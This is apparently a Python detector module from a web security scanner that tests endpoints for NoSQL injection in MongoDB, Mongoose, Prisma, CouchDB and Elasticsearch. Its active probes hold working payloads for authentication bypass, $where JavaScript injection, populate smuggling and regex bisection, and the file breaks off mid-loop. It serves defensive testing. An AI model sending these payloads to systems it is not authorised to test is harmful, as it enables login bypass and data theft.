"""NoSQL Injection (MongoDB / Mongoose / Prisma / CouchDB / Elasticsearch / DynamoDB) detector.

Passive (`detector_fn: passive`):
  - Detects MongoDB / Mongoose / Prisma / CouchDB / Elasticsearch / DynamoDB / JS errors.
  - Flags observed $-operator syntax in URL/JSON bodies and nested filter/populate surfaces.
  - Flags JSON auth/lookup endpoints accepting scalar identity/credential or ORM filter fields.

Active (`detector_fn: active`, scope-gated via SafeClient):
  - Deep 3-level nested JSON & GraphQL variables operator matrix ($ne, $gt, $exists, $regex,
    $nin, $elemMatch, $expr), plus JSON array wrapping bypass, top-level $where JS tautology,
    ORM/Prisma filter operators (`not` vs `equals`), CouchDB Mango `selector`, & Elasticsearch DSL.
  - Form-to-JSON Content-Type upgrade (`urlencoded` -> `application/json` with `$ne`) alongside
    form-urlencoded bracket operator differentials ([$ne] vs [$eq]).
  - URL bracket operator differentials ([$ne], [$gt], [$regex], [$nin], [$exists], [$expr]),
    Mongoose `.populate().match` smuggling (`[match][$where]`, CVE-2024-53900 / CVE-2025-23061),
    and regex character-range blind bisection oracle verification (`^[a-mA-M0-9]` vs `^[n-zN-Z]`).
  - Server-side JS ($where) boolean differentials across single-quote, double-quote,
    numeric, and bounded 2-second timing (`sleep(2000)` vs `sleep(0)` control) contexts.
"""
from __future__ import annotations

import json
import re
import time
from typing import Any
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

from checks.base import CheckInput
from checks.common import build_evidence, clean_req_headers, collect_flows, hdr_map, make_finding
from core.http import SafeClient
from core.models import Confidence, Finding, Severity
from engine.diff import _is_error_body

_now = time.monotonic

_NOSQL_ERR_RE = re.compile(
    r"(?i)(MongoError|MongoServerError|MongoNetworkError|MongoParseError|MongoBulkWriteError|"
    r"CastError|BSONTypeError|BSONObj|MongooseError|StrictPopulateError|CouchDB|"
    r"DynamoDB.*ValidationException|PrismaClient(?:Validation|KnownRequest)Error|"
    r"SearchPhaseExecutionException|parsing_exception|WRONGTYPE Operation|"
    r"unknown operator: \$|cannot apply \$\w+|SyntaxError:\s*Unexpected|E11000 duplicate key)"
)
_AUTH_JSON_PATH = re.compile(r"(?i)(login|signin|auth|forgot|reset|verify|lookup|search|user|filter|query)")
_SEARCH_DSL_PATH_RE = re.compile(r"(?i)(search|query|find|select|elastic|es|mango|index|catalog)")
_AUTH_FIELD_KEYS = frozenset({"username", "user", "email", "password", "pass", "token", "code", "id", "q", "query"})
_NESTED_FILTER_CONTAINERS = frozenset({"filter", "filters", "where", "criteria", "populate", "credentials", "query", "selector", "variables", "input"})
_SENSITIVE_SKIP_KEYS = frozenset({"csrf", "csrf_token", "_csrf", "xsrf", "access_token", "id_token"})
_CRED_AUTH_PATH_RE = re.compile(r"(?i)(login|signin|auth|verify)")
_OP_IN_REQ_RE = re.compile(
    r"(\[\$(?:ne|gt|lt|gte|lte|regex|exists|where|in|nin|expr|elemMatch)\]"
    r"|\$(?:ne|gt|regex|where|expr|nin|elemMatch)\b)"
)
_DESTRUCTIVE_PATH_RE = re.compile(
    r"(?i)(?:^|[/_-])(delete|remove|destroy|drop|logout|signout|revoke|transfer|pay|checkout|purchase)(?:$|[/_-])"
)
_IMPOSSIBLE = "__ar_impossible_9x__"


def _nosql_finding(
    ci: CheckInput,
    *,
    fid: str,
    title: str,
    severity: str,
    confidence: str,
    endpoint: str,
    classification: str,
    methodology: str,
    param: str = "",
    false_positive_assessment: str = "",
    reproduction_steps: str = "",
    remediation: str = "",
    extra: dict[str, Any] | None = None,
    poc: str = "",
    notes: str = "",
) -> Finding:
    ev = build_evidence(
        classification=classification,
        methodology=methodology,
        target=endpoint,
        param=param,
        false_positive_assessment=false_positive_assessment,
        reproduction_steps=reproduction_steps,
        remediation=(
            remediation
            or "Validate that user inputs are strict primitives (string/number), strip keys starting with `$` or containing `.` (`express-mongo-sanitize`), patch Mongoose (>=8.9.5)/Prisma, and avoid `$where` JS evaluation."
        ),
        extra=extra,
    )
    return make_finding(
        ci.signature,
        fid=fid,
        title=title,
        category="nosqli",
        severity=severity,
        confidence=confidence,
        endpoint=endpoint,
        default_ref="OWASP WSTG-INPV-05",
        evidence=ev,
        poc=poc,
        notes=notes,
    )


def _extract_json_targets(
    obj: dict[str, Any], ep: str, prefix: tuple[str, ...] = (), depth: int = 0,
) -> tuple[list[tuple[tuple[str, ...], str]], list[tuple[tuple[str, ...], str]]]:
    """Recursively extract `(priority_auth_targets, general_nested_scalar_targets)` up to depth 3."""
    prio: list[tuple[tuple[str, ...], str]] = []
    other: list[tuple[tuple[str, ...], str]] = []
    if depth > 2:
        return prio, other
    for k, v in obj.items():
        kl = str(k).lower()
        if kl in _SENSITIVE_SKIP_KEYS:
            continue
        cur = prefix + (str(k),)
        lbl = ".".join(cur)
        if isinstance(v, str) and str(k) != "query":
            if kl in _AUTH_FIELD_KEYS and _AUTH_JSON_PATH.search(ep):
                prio.append((cur, lbl))
            elif len(v) <= 120:
                other.append((cur, lbl))
        elif isinstance(v, dict) and kl in _NESTED_FILTER_CONTAINERS:
            sp, so = _extract_json_targets(v, ep, cur, depth + 1)
            prio.extend(sp)
            other.extend(so)
    return prio, other


def _set_json_path(obj: dict[str, Any], path: tuple[str, ...], val: Any) -> dict[str, Any]:
    clone = dict(obj)
    if len(path) == 1:
        clone[path[0]] = val
    elif len(path) > 1 and isinstance(clone.get(path[0]), dict):
        clone[path[0]] = _set_json_path(clone[path[0]], path[1:], val)
    return clone


def run_passive(ci: CheckInput) -> list[Finding]:
    """Passive NoSQL/ORM error, operator-in-traffic, and nested JSON filter/populate surface detection."""
    out: list[Finding] = []
    seen: set[tuple[str, str]] = set()

    for fr in collect_flows(ci):
        ep = (fr.path or "").split("?")[0]
        body = fr.resp_body or ""
        req = (fr.url or "") + " " + (fr.req_body or "")

        m = _NOSQL_ERR_RE.search(body)
        if m and ("err", ep) not in seen:
            seen.add(("err", ep))
            out.append(_nosql_finding(
                ci,
                fid="nosqli_error_leak",
                title=f"NoSQL/ORM error leaked in response ({ep})",
                severity=Severity.MEDIUM.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                classification="Passive NoSQL/ORM Error Trace",
                methodology="passive_nosql_error_fingerprint",
                extra={"match": m.group(0), "endpoint": ep},
                notes="Response leaks MongoDB/Mongoose/Prisma/Elasticsearch/BSON error details.",
            ))

        if _OP_IN_REQ_RE.search(req) and ("op_seen", ep) not in seen:
            seen.add(("op_seen", ep))
            out.append(_nosql_finding(
                ci,
                fid="nosqli_operator_in_traffic",
                title=f"NoSQL operator syntax observed in request ({ep})",
                severity=Severity.INFO.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                classification="NoSQL Query Operator in Request",
                methodology="passive_operator_syntax_audit",
                extra={"endpoint": ep},
                notes="Verify server rejects $-operators and enforces primitive string types.",
            ))

        if fr.method.upper() == "POST" and "{" in (fr.req_body or ""):
            try:
                j = json.loads(fr.req_body or "{}")
            except Exception:
                j = None
            if isinstance(j, dict):
                prio, _ = _extract_json_targets(j, ep)
                if prio and ("json_surface", ep) not in seen:
                    seen.add(("json_surface", ep))
                    keys = [lbl for _, lbl in prio]
                    out.append(_nosql_finding(
                        ci,
                        fid="nosqli_json_auth_surface",
                        title=f"JSON auth/lookup surface for NoSQL operator injection ({ep})",
                        severity=Severity.INFO.value,
                        confidence=Confidence.LOW.value,
                        endpoint=ep,
                        param=", ".join(keys),
                        classification="JSON Scalar Auth/Lookup Surface",
                        methodology="passive_json_schema_discovery",
                        extra={"fields": keys, "endpoint": ep},
                        poc=f'POST {ep} with {{"{keys[0]}":{{"$ne":null}}}}',
                        notes="Test JSON operator injection ($ne, $gt, $nin, $regex, $exists, $expr) on scalar auth/lookup fields.",
                    ))
                orm_keys = [k for k in j if str(k).lower() in ("populate", "where", "filter", "selector") and isinstance(j[k], (str, dict))]
                if orm_keys and ("orm_surface", ep) not in seen:
                    seen.add(("orm_surface", ep))
                    out.append(_nosql_finding(
                        ci,
                        fid="nosqli_orm_filter_surface",
                        title=f"ODM/ORM filter/populate object surface (`{', '.join(orm_keys)}`) at {ep}",
                        severity=Severity.INFO.value,
                        confidence=Confidence.MEDIUM.value,
                        endpoint=ep,
                        param=", ".join(orm_keys),
                        classification="ORM Filter / Mongoose Populate Surface",
                        methodology="passive_orm_populate_filter_audit",
                        extra={"keys": orm_keys, "endpoint": ep},
                        notes="Verify ORM filter/populate inputs reject nested `$where`/`$ne`/`equals` operator smuggling (CVE-2024-53900 pattern).",
                    ))
    return out


def _auth_success_signal(resp) -> bool:
    if resp is None:
        return False
    if resp.status_code in (301, 302, 303, 307):
        return True
    if resp.status_code != 200 or _is_error_body(resp.text or ""):
        return False
    txt = (resp.text or "").lower()
    hdrs = hdr_map(dict(resp.headers or {}))
    return (
        "access_token" in txt
        or "id_token" in txt
        or '"token"' in txt
        or '"authenticated":true' in txt.replace(" ", "")
        or "set-cookie" in hdrs
    )


def _is_boolean_diverged(resp_false, resp_true, delta_tol: int = 25) -> bool:
    if resp_false is None or resp_true is None:
        return False
    if resp_true.status_code != 200 or _is_error_body(resp_true.text or ""):
        return False
    return (
        resp_false.status_code in (401, 403, 404)
        or (resp_false.status_code == 200 and len(resp_true.text or "") - len(resp_false.text or "") > delta_tol)
    )


def _probe_search_dsl_nosqli(ci: CheckInput, client: SafeClient, fr, ep: str, orig: dict[str, Any], hdrs: dict[str, str], out: list[Finding]) -> bool:
    """Test CouchDB Mango selector & Elasticsearch DSL error/boolean injection on search/index routes."""
    if not (_SEARCH_DSL_PATH_RE.search(ep) or "selector" in orig or "query" in orig):
        return False
    # 1) CouchDB Mango selector (`{"selector":{"_id":{"$gt":null}}}` vs `$eq`)
    mango_f = {"selector": {"_id": {"$eq": _IMPOSSIBLE}}}
    mango_t = {"selector": {"_id": {"$gt": None}}}
    try:
        rm_f = client.post(fr.url, headers=hdrs, content=json.dumps(mango_f).encode(), reason="nosqli:couch_mango_f")
        rm_t = client.post(fr.url, headers=hdrs, content=json.dumps(mango_t).encode(), reason="nosqli:couch_mango_t")
    except Exception:
        rm_f, rm_t = None, None
    if _is_boolean_diverged(rm_f, rm_t):
        out.append(_nosql_finding(
            ci,
            fid="nosqli_couchdb_mango_selector",
            title=f"CouchDB Mango selector injection (`$gt: null`) at {ep}",
            severity=Severity.HIGH.value,
            confidence=Confidence.HIGH.value,
            endpoint=ep,
            param="selector._id",
            classification="CouchDB Mango Selector Injection",
            methodology="active_couchdb_mango_selector_diff",
            extra={"endpoint": ep, "false_len": len(rm_f.text or ""), "true_len": len(rm_t.text or "")},
            poc=json.dumps(mango_t),
            notes="CouchDB Mango `_id: {$gt: null}` returned records while `$eq` sentinel returned empty.",
        ))
        return True

    # 2) Elasticsearch Query DSL syntax probe
    es_probe = {"query": {"query_string": {"query": "AND ["}}}
    try:
        re_p = client.post(fr.url, headers=hdrs, content=json.dumps(es_probe).encode(), reason="nosqli:es_dsl_syntax")
    except Exception:
        re_p = None
    if re_p is not None and re.search(r"(?i)(parsing_exception|SearchPhaseExecutionException|query_shard_exception)", re_p.text or ""):
        out.append(_nosql_finding(
            ci,
            fid="nosqli_elasticsearch_dsl_injection",
            title=f"Elasticsearch Query DSL injection (`query_string`) at {ep}",
            severity=Severity.HIGH.value,
            confidence=Confidence.HIGH.value,
            endpoint=ep,
            param="query.query_string",
            classification="Elasticsearch DSL Injection",
            methodology="active_elasticsearch_dsl_syntax_probe",
            extra={"endpoint": ep, "status": re_p.status_code},
            poc=json.dumps(es_probe),
            notes="Injected Elasticsearch `query_string` DSL triggered native Elasticsearch parser error.",
        ))
        return True
    return False


def _probe_json_post(ci: CheckInput, client: SafeClient, fr, ep: str, out: list[Finding]) -> None:
    """Test deep JSON POST bodies for operator auth bypass, array confusion, $expr/$where/ORM filters, & DSL."""
    if not hasattr(client, "post"):
        return
    try:
        orig = json.loads(fr.req_body or "{}")
    except Exception:
        return
    if not isinstance(orig, dict):
        return

    prio, other = _extract_json_targets(orig, ep)
    targets = prio if prio else other[:3]
    if not targets:
        return

    hdrs = clean_req_headers(fr.req_headers)
    hdrs.setdefault("Content-Type", "application/json")

    imp_payload = dict(orig)
    eq_payload = dict(orig)
    for jp, _ in targets:
        imp_payload = _set_json_path(imp_payload, jp, _IMPOSSIBLE)
        eq_payload = _set_json_path(eq_payload, jp, {"$eq": _IMPOSSIBLE})

    try:
        r_imp = client.post(fr.url, headers=hdrs, content=json.dumps(imp_payload).encode(), reason="nosqli:json_baseline")
    except Exception:
        return

    op_variants: list[tuple[str, Any]] = [
        ("$ne", {"$ne": _IMPOSSIBLE}),
        ("$gt", {"$gt": ""}),
        ("$nin", {"$nin": [_IMPOSSIBLE]}),
        ("$exists", {"$exists": True}),
        ("$regex", {"$regex": "^[a-zA-Z0-9]"}),
        ("$elemMatch", {"$elemMatch": {"$ne": _IMPOSSIBLE}}),
    ]
    param_label = ", ".join(lbl for _, lbl in targets)

    for op_name, op_val in op_variants:
        op_payload = dict(orig)
        for jp, _ in targets:
            op_payload = _set_json_path(op_payload, jp, op_val)
        try:
            r_op = client.post(fr.url, headers=hdrs, content=json.dumps(op_payload).encode(), reason=f"nosqli:json_{op_name}")
        except Exception:
            continue
        if r_op is None:
            continue

        err_m = _NOSQL_ERR_RE.search(r_op.text or "")
        if err_m and not _NOSQL_ERR_RE.search(fr.resp_body or ""):
            out.append(_nosql_finding(
                ci,
                fid="nosqli_json_error",
                title=f"NoSQL operator ({op_name}) triggered DB error at {ep}",
                severity=Severity.HIGH.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                param=param_label,
                classification=f"Error-Based JSON NoSQL Injection ({op_name})",
                methodology="active_json_operator_error_probe",
                extra={"endpoint": ep, "operator": op_name, "match": err_m.group(0), "status": r_op.status_code},
                poc=json.dumps(op_payload),
                notes=f"Sending {op_name} object caused a MongoDB/ORM/BSON error.",
            ))
            return

        if prio and _auth_success_signal(r_op) and not _auth_success_signal(r_imp):
            out.append(_nosql_finding(
                ci,
                fid="nosqli_auth_bypass",
                title=f"NoSQL Authentication Bypass via JSON {op_name} operator at {ep}",
                severity=Severity.CRITICAL.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                param=param_label,
                classification=f"JSON NoSQL Auth Bypass ({op_name})",
                methodology="active_json_operator_auth_diff",
                false_positive_assessment="Impossible scalar baseline failed auth while JSON operator object authenticated successfully.",
                extra={
                    "endpoint": ep,
                    "operator": op_name,
                    "baseline_status": r_imp.status_code if r_imp else None,
                    "operator_status": r_op.status_code,
                },
                poc=json.dumps(op_payload),
                notes=f"JSON {op_name} operator authenticated/succeeded while impossible scalar baseline failed.",
            ))
            return

    # JSON Array wrapping bypass (`{"username": [orig, {"$ne": _IMPOSSIBLE}]}`) when scalar dict ops failed
    if prio:
        arr_payload = dict(orig)
        for jp, _ in prio:
            arr_payload = _set_json_path(arr_payload, jp, [_IMPOSSIBLE, {"$ne": _IMPOSSIBLE}])
        try:
            r_arr = client.post(fr.url, headers=hdrs, content=json.dumps(arr_payload).encode(), reason="nosqli:json_array_wrap")
        except Exception:
            r_arr = None
        if r_arr is not None and _auth_success_signal(r_arr) and not _auth_success_signal(r_imp):
            out.append(_nosql_finding(
                ci,
                fid="nosqli_array_type_confusion",
                title=f"NoSQL Auth Bypass via JSON array wrapping (`[{{\"$ne\": ...}}]`) at {ep}",
                severity=Severity.CRITICAL.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                param=param_label,
                classification="JSON Array Type-Confusion NoSQL Bypass",
                methodology="active_json_array_operator_wrap",
                extra={"endpoint": ep, "operator_status": r_arr.status_code},
                poc=json.dumps(arr_payload),
                notes="Schema check skipped nested operator objects embedded inside JSON array values.",
            ))
            return

    # Non-login JSON lookup boolean differentials ($ne vs $eq, $expr, top-level $where, ORM Prisma filter, CouchDB/ES)
    if not _CRED_AUTH_PATH_RE.search(ep):
        ne_payload = dict(orig)
        for jp, _ in targets:
            ne_payload = _set_json_path(ne_payload, jp, {"$ne": _IMPOSSIBLE})
        try:
            r_eq = client.post(fr.url, headers=hdrs, content=json.dumps(eq_payload).encode(), reason="nosqli:json_eq")
            r_ne = client.post(fr.url, headers=hdrs, content=json.dumps(ne_payload).encode(), reason="nosqli:json_ne_diff")
        except Exception:
            r_eq, r_ne = None, None
        if _is_boolean_diverged(r_eq, r_ne):
            out.append(_nosql_finding(
                ci,
                fid="nosqli_json_boolean_diff",
                title=f"JSON NoSQL operator boolean divergence ($ne vs $eq) at {ep}",
                severity=Severity.HIGH.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                param=param_label,
                classification="JSON NoSQL Operator Boolean Injection",
                methodology="active_json_eq_vs_ne_diff",
                extra={"endpoint": ep, "eq_len": len(r_eq.text or ""), "ne_len": len(r_ne.text or "")},
                poc=json.dumps(ne_payload),
                notes="JSON $ne operator returned dataset while $eq impossible filter returned empty/error.",
            ))
            return

        # $expr aggregation pipeline injection
        first_jp, first_lbl = targets[0]
        expr_f = dict(orig, **{"$expr": {"$eq": [1, 2]}})
        expr_t = dict(orig, **{"$expr": {"$eq": [1, 1]}})
        try:
            r_ef = client.post(fr.url, headers=hdrs, content=json.dumps(expr_f).encode(), reason="nosqli:json_expr_f")
            r_et = client.post(fr.url, headers=hdrs, content=json.dumps(expr_t).encode(), reason="nosqli:json_expr_t")
        except Exception:
            r_ef, r_et = None, None
        if _is_boolean_diverged(r_ef, r_et):
            out.append(_nosql_finding(
                ci,
                fid="nosqli_expr_injection",
                title=f"MongoDB Aggregation `$expr` injection at {ep}",
                severity=Severity.CRITICAL.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                param=first_lbl,
                classification="Aggregation Pipeline $expr Injection",
                methodology="active_json_expr_boolean_diff",
                extra={"endpoint": ep, "false_len": len(r_ef.text or ""), "true_len": len(r_et.text or "")},
                poc=json.dumps(expr_t),
                notes="MongoDB `$expr` aggregation expression evaluated server-side.",
            ))
            return

        # Top-level $where JSON injection
        w_f = dict(orig, **{"$where": "1==2"})
        w_t = dict(orig, **{"$where": "1==1"})
        try:
            rw_f = client.post(fr.url, headers=hdrs, content=json.dumps(w_f).encode(), reason="nosqli:json_where_f")
            rw_t = client.post(fr.url, headers=hdrs, content=json.dumps(w_t).encode(), reason="nosqli:json_where_t")
        except Exception:
            rw_f, rw_t = None, None
        if _is_boolean_diverged(rw_f, rw_t):
            out.append(_nosql_finding(
                ci,
                fid="nosqli_where_js_injection",
                title=f"NoSQL JSON `$where` Server-Side JS injection at {ep}",
                severity=Severity.CRITICAL.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                param="$where",
                classification="MongoDB Server-Side JS ($where) Injection",
                methodology="active_json_where_key_diff",
                extra={"endpoint": ep, "false_len": len(rw_f.text or ""), "true_len": len(rw_t.text or "")},
                poc=json.dumps(w_t),
                notes="Top-level `$where` JS predicate was evaluated in JSON query.",
            ))
            return

        # ORM / Prisma filter operator confusion (`{"not": _IMPOSSIBLE}` vs `{"equals": _IMPOSSIBLE}`)
        orm_f = _set_json_path(orig, first_jp, {"equals": _IMPOSSIBLE})
        orm_t = _set_json_path(orig, first_jp, {"not": _IMPOSSIBLE})
        try:
            ro_f = client.post(fr.url, headers=hdrs, content=json.dumps(orm_f).encode(), reason="nosqli:orm_equals")
            ro_t = client.post(fr.url, headers=hdrs, content=json.dumps(orm_t).encode(), reason="nosqli:orm_not")
        except Exception:
            ro_f, ro_t = None, None
        if _is_boolean_diverged(ro_f, ro_t):
            out.append(_nosql_finding(
                ci,
                fid="nosqli_orm_filter_injection",
                title=f"ORM / Prisma object filter injection (`not` vs `equals`) on '{first_lbl}' at {ep}",
                severity=Severity.HIGH.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                param=first_lbl,
                classification="ORM Object Filter Operator Injection",
                methodology="active_orm_filter_not_vs_equals_diff",
                extra={"endpoint": ep, "param": first_lbl, "true_len": len(ro_t.text or ""), "false_len": len(ro_f.text or "")},
                poc=json.dumps(orm_t),
                notes="Scalar field accepted nested ORM filter operators (`not`/`equals`) instead of strict primitive type.",
            ))
            return

        _probe_search_dsl_nosqli(ci, client, fr, ep, orig, hdrs, out)


def _probe_form_and_json_upgrade(ci: CheckInput, client: SafeClient, fr, ep: str, out: list[Finding]) -> None:
    """Test form-urlencoded `[$ne]` vs `[$eq]` AND Content-Type JSON upgrade bypass."""
    if not hasattr(client, "post"):
        return
    form_params = parse_qsl(fr.req_body or "", keep_blank_values=True)
    if not form_params:
        return
    hdrs = clean_req_headers(fr.req_headers)
    for idx, (k, _v) in enumerate(form_params[:4]):
        q_eq = [(f"{pk}[$eq]" if i == idx else pk, _IMPOSSIBLE if i == idx else pv) for i, (pk, pv) in enumerate(form_params)]
        q_ne = [(f"{pk}[$ne]" if i == idx else pk, _IMPOSSIBLE if i == idx else pv) for i, (pk, pv) in enumerate(form_params)]
        try:
            rf = client.post(fr.url, headers=hdrs, content=urlencode(q_eq).encode(), reason=f"nosqli:form_eq:{k}")
            rt = client.post(fr.url, headers=hdrs, content=urlencode(q_ne).encode(), reason=f"nosqli:form_ne:{k}")
        except Exception:
            continue
        if _is_boolean_diverged(rf, rt) or (_auth_success_signal(rt) and not _auth_success_signal(rf)):
            out.append(_nosql_finding(
                ci,
                fid="nosqli_bracket_operator",
                title=f"Form NoSQL bracket operator injection ([$ne] vs [$eq]) on '{k}' at {ep}",
                severity=Severity.CRITICAL.value if _CRED_AUTH_PATH_RE.search(ep) else Severity.HIGH.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                param=k,
                classification="Form-Encoded Bracket Operator Injection",
                methodology="active_form_bracket_ne_vs_eq",
                extra={"param": k, "eq_status": rf.status_code if rf else None, "ne_status": rt.status_code if rt else None},
                notes="Form body param[$ne] diverged/authenticated vs param[$eq] impossible filter.",
            ))
            return

    jh = dict(hdrs)
    jh["Content-Type"] = "application/json"
    base_d = {k: _IMPOSSIBLE for k, _ in form_params}
    ne_d = {k: {"$ne": _IMPOSSIBLE} for k, _ in form_params}
    try:
        rj_f = client.post(fr.url, headers=jh, content=json.dumps(base_d).encode(), reason="nosqli:form_ct_json_base")
        rj_t = client.post(fr.url, headers=jh, content=json.dumps(ne_d).encode(), reason="nosqli:form_ct_json_ne")
    except Exception:
        return
    if _is_boolean_diverged(rj_f, rj_t) or (_auth_success_signal(rj_t) and not _auth_success_signal(rj_f)):
        out.append(_nosql_finding(
            ci,
            fid="nosqli_auth_bypass" if _CRED_AUTH_PATH_RE.search(ep) else "nosqli_json_boolean_diff",
            title=f"Form-to-JSON Content-Type NoSQL injection bypass at {ep}",
            severity=Severity.CRITICAL.value if _CRED_AUTH_PATH_RE.search(ep) else Severity.HIGH.value,
            confidence=Confidence.HIGH.value,
            endpoint=ep,
            param=", ".join(k for k, _ in form_params[:3]),
            classification="Content-Type JSON NoSQL Operator Injection",
            methodology="active_form_to_json_ct_operator",
            extra={"endpoint": ep, "upgraded_ct": "application/json"},
            poc=json.dumps(ne_d),
            notes="Form endpoint also parsed application/json and evaluated `$ne` operator objects.",
        ))


def run_active(ci: CheckInput) -> list[Finding]:
    """Run active NoSQL JSON, deep nested/ORM, CouchDB/ES DSL, form/CT-upgrade, populate, & JS/time probes."""
    out: list[Finding] = []
    seen: set[tuple[str, ...]] = set()
    client = SafeClient(ci.ctx)

    try:
        flows = collect_flows(ci, include_recon=True)

        # 1) JSON POST operator probes (auth, nested variables/filter, array wrap, $expr, $where, ORM, DSL)
        for fr in flows:
            if fr.method.upper() != "POST" or "{" not in (fr.req_body or ""):
                continue
            ep = (fr.path or "").split("?")[0]
            if _DESTRUCTIVE_PATH_RE.search(ep) or ("json_active", ep) in seen:
                continue
            seen.add(("json_active", ep))
            _probe_json_post(ci, client, fr, ep, out)

        # 2) Form-urlencoded POST bracket probes + Content-Type JSON upgrade
        for fr in flows:
            if fr.method.upper() != "POST":
                continue
            req_ct = hdr_map(fr.req_headers).get("content-type", "").lower()
            ep = (fr.path or "").split("?")[0]
            if "x-www-form-urlencoded" not in req_ct or _DESTRUCTIVE_PATH_RE.search(ep):
                continue
            if ("form_active", ep) in seen:
                continue
            seen.add(("form_active", ep))
            _probe_form_and_json_upgrade(ci, client, fr, ep, out)

        # 3) GET query params: bracket operators + regex bisection + Mongoose populate + $where JS/time diff
        for fr in flows:
            if fr.method.upper() != "GET":
                continue
            p = urlparse(fr.url)
            params = parse_qsl(p.query, keep_blank_values=True)
            if not params:
                continue
            ep = p.path
            hdrs = clean_req_headers(fr.req_headers)

            for idx, (k, orig_v) in enumerate(params):
                if ("get_op", ep, k) in seen:
                    continue
                seen.add(("get_op", ep, k))

                bracket_hit = False
                for op_label, f_op, f_val, t_op, t_val in (
                    ("$ne", "$eq", _IMPOSSIBLE, "$ne", _IMPOSSIBLE),
                    ("$gt", "$gt", "zzzzzzzz_ar7z", "$gt", ""),
                    ("$regex", "$regex", f"^{_IMPOSSIBLE}", "$regex", "^"),
                    ("$nin", "$in", _IMPOSSIBLE, "$nin", _IMPOSSIBLE),
                    ("$exists", "$exists", "false", "$exists", "true"),
                    ("$expr", "$expr", "false", "$expr", "true"),
                ):
                    q_f = [(f"{pk}[{f_op}]" if i == idx else pk, f_val if i == idx else pv) for i, (pk, pv) in enumerate(params)]
                    q_t = [(f"{pk}[{t_op}]" if i == idx else pk, t_val if i == idx else pv) for i, (pk, pv) in enumerate(params)]
                    url_f = urlunparse(p._replace(query=urlencode(q_f)))
                    url_t = urlunparse(p._replace(query=urlencode(q_t)))
                    try:
                        rf = client.get(url_f, headers=hdrs, reason=f"nosqli:bracket_f_{op_label}:{k}")
                        rt = client.get(url_t, headers=hdrs, reason=f"nosqli:bracket_t_{op_label}:{k}")
                    except Exception:
                        continue
                    if rt is not None and _NOSQL_ERR_RE.search(rt.text or ""):
                        out.append(_nosql_finding(
                            ci,
                            fid="nosqli_bracket_error",
                            title=f"NoSQL bracket operator error on '{k}' at {ep}",
                            severity=Severity.HIGH.value,
                            confidence=Confidence.HIGH.value,
                            endpoint=ep,
                            param=k,
                            classification="Error-Based Bracket Operator Injection",
                            methodology="active_bracket_operator_error_probe",
                            extra={"param": k, "operator": op_label, "url": url_t},
                            poc=url_t,
                            notes="Bracket operator triggered MongoDB/ORM/BSON error.",
                        ))
                        bracket_hit = True
                        break
                    if _is_boolean_diverged(rf, rt):
                        extra_info: dict[str, Any] = {
                            "param": k,
                            "operator": op_label,
                            "false_len": len(rf.text or ""),
                            "true_len": len(rt.text or ""),
                            "false_status": rf.status_code,
                            "true_status": rt.status_code,
                        }
                        # Safe regex character-bisection oracle confirmation (`^[a-mA-M0-9]` vs `^[n-zN-Z]`)
                        if op_label == "$regex":
                            q_h1 = [(f"{pk}[$regex]" if i == idx else pk, "^[a-mA-M0-9]" if i == idx else pv) for i, (pk, pv) in enumerate(params)]
                            q_h2 = [(f"{pk}[$regex]" if i == idx else pk, "^[n-zN-Z]" if i == idx else pv) for i, (pk, pv) in enumerate(params)]
                            try:
                                r_h1 = client.get(urlunparse(p._replace(query=urlencode(q_h1))), headers=hdrs, reason=f"nosqli:regex_half1:{k}")
                                r_h2 = client.get(urlunparse(p._replace(query=urlencode(q_h2))), headers=hdrs, reason=f"nosqli:regex_half2:{k}")
                                h1_ok = _is_boolean_diverged(rf, r_h1)
                                h2_ok = _is_boolean_diverged(rf, r_h2)
                                if h1_ok != h2_ok:
                                    extra_info["regex_bisection_oracle"] = "left_a_m" if h1_ok else "right_n_z"
                            except Exception:
                                pass
                        out.append(_nosql_finding(
                            ci,
                            fid="nosqli_bracket_operator",
                            title=f"NoSQL bracket operator injection ({op_label}) on '{k}' at {ep}",
                            severity=Severity.HIGH.value,
                            confidence=Confidence.HIGH.value,
                            endpoint=ep,
                            param=k,
                            classification=f"URL Bracket NoSQL Operator Injection ({op_label})",
                            methodology=f"active_bracket_{op_label}_boolean_diff",
                            extra=extra_info,
                            poc=url_t,
                            notes=f"param[{t_op}] returned records while false/impossible control returned empty/error.",
                        ))
                        bracket_hit = True
                        break
                if bracket_hit:
                    continue

                # Mongoose `.populate({match:{$where:...}})` smuggling (CVE-2024-53900 / CVE-2025-23061 pattern)
                qf_pop = [(f"{pk}[match][$where]" if i == idx else pk, "1==2" if i == idx else pv) for i, (pk, pv) in enumerate(params)]
                qt_pop = [(f"{pk}[match][$where]" if i == idx else pk, "1==1" if i == idx else pv) for i, (pk, pv) in enumerate(params)]
                u_pf = urlunparse(p._replace(query=urlencode(qf_pop)))
                u_pt = urlunparse(p._replace(query=urlencode(qt_pop)))
                try:
                    rpf = client.get(u_pf, headers=hdrs, reason=f"nosqli:pop_f:{k}")
                    rpt = client.get(u_pt, headers=hdrs, reason=f"nosqli:pop_t:{k}")
                except Exception:
                    rpf, rpt = None, None
                if _is_boolean_diverged(rpf, rpt):
                    out.append(_nosql_finding(
                        ci,
                        fid="nosqli_mongoose_populate_smuggle",
                        title=f"Mongoose `.populate()` `$where` match smuggling (`{k}[match][$where]`) at {ep}",
                        severity=Severity.CRITICAL.value,
                        confidence=Confidence.HIGH.value,
                        endpoint=ep,
                        param=k,
                        classification="Mongoose Populate Query Smuggling (CVE-2024-53900 / CVE-2025-23061)",
                        methodology="active_mongoose_populate_match_where",
                        extra={"param": k, "false_len": len(rpf.text or ""), "true_len": len(rpt.text or "")},
                        poc=u_pt,
                        notes="Query parameter parsed nested `[match][$where]` object and evaluated JS predicate.",
                    ))
                    continue

                # 3b) $where JS boolean differentials across single-quote, double-quote, and numeric contexts
                where_hit = False
                for q_style, false_expr, true_expr in (
                    ("single_quote", "' && '1'=='2", "' || '1'=='1"),
                    ("double_quote", '" && "1"=="2', '" || "1"=="1'),
                    ("numeric_expr", "1 && 1==2", "1 || 1==1"),
                ):
